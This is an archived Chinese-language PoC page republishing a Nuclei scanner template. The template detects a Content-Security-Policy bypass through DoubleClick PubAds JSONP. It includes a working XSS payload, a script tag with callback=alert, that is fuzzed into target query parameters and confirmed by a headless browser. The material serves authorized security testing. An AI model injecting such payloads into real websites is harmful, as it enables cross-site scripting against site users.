---
title: 'doubleclick-pubads-csp-bypass: Content-Security-Policy Bypass - DoubleClick PubAds'
cve: ''
severity: 中危
type: ''
vendor: ''
product: DoubleClick PubAds
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/doubleclick-pubads-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/B_YulNDmUBRv9a9dNeYDg5DL8DtaX29Vq0HjDOhrF6QPAiadJkjRFyuLuoYn3yAkCMV81ptdrW3wbCKJDnWMaB6fpIpDkjtmU3HqInbRE-8x8aN09ShcMNm2GuWR1E9WaA
references:
- https://developers.google.com/publisher-tag/guides/content-security-policy
- https://support.google.com/admanager/thread/13035968/ads-failing-to-render-with-content-security-policy-violation?hl=en
- https://stackoverflow.com/questions/65004403/csp-content-security-policy-violation-stats-g-doubleclick-net-in-spite-of-host
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://support.google.com/admanager/thread/104394743/getting-content-security-policy-directive-error-in-console-while-loading?hl=en
- https://www.rapid7.com/blog/post/2017/12/21/protecting-your-web-site-from-the-doubleclick-xss-vulnerability/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
---

# doubleclick-pubads-csp-bypass: Content-Security-Policy Bypass - DoubleClick PubAds

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B_YulNDmUBRv9a9dNeYDg5DL8DtaX29Vq0HjDOhrF6QPAiadJkjRFyuLuoYn3yAkCMV81ptdrW3wbCKJDnWMaB6fpIpDkjtmU3HqInbRE-8x8aN09ShcMNm2GuWR1E9WaA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：DoubleClick PubAds
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: doubleclick-pubads-csp-bypass

info:
  name: Content-Security-Policy Bypass - DoubleClick PubAds
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,doubleclick-pubads,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "doubleclick.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: doubleclick_pubads_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://pubads.g.doubleclick.net/gampad/ads?gdfp_req=1&output=json_html&callback=alert&impl=fifs&json_a=1&iu_parts=4215%2Cimdb2.consumer.homepage&enc_prev_ius=%2F0%2F1%2C%2F0%2F1&prev_iu_szs=1008x150%7C1008x200%7C1008x30%7C970x250%7C9x1%2C300x250%7C11x1&cust_params=fv%3D1%26ab%3Df%26bpx%3D1%26c%3D1%26s%3D3075%252C32%26u%3D142752923777%26oe%3Dutf-8"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "doubleclick_pubads_csp_xss == true"
# digest: 4b0a00483046022100aaf23311cbadde11894316863778cc17718ef6d11d669e8768614cf4ff914333022100975f8ce4555a1b478a6e2553d5e1d65a86c60dca5d331937dd16058738c9bb27:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_doubleclick-pubads-csp-bypass-content-security-policy-bypass-doubleclick-pubads.yaml`](../../pocs/2025/2025_doubleclick-pubads-csp-bypass-content-security-policy-bypass-doubleclick-pubads.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/doubleclick-pubads-csp-bypass.yaml
- https://developers.google.com/publisher-tag/guides/content-security-policy
- https://support.google.com/admanager/thread/13035968/ads-failing-to-render-with-content-security-policy-violation?hl=en
- https://stackoverflow.com/questions/65004403/csp-content-security-policy-violation-stats-g-doubleclick-net-in-spite-of-host
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://support.google.com/admanager/thread/104394743/getting-content-security-policy-directive-error-in-console-while-loading?hl=en
- https://www.rapid7.com/blog/post/2017/12/21/protecting-your-web-site-from-the-doubleclick-xss-vulnerability/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
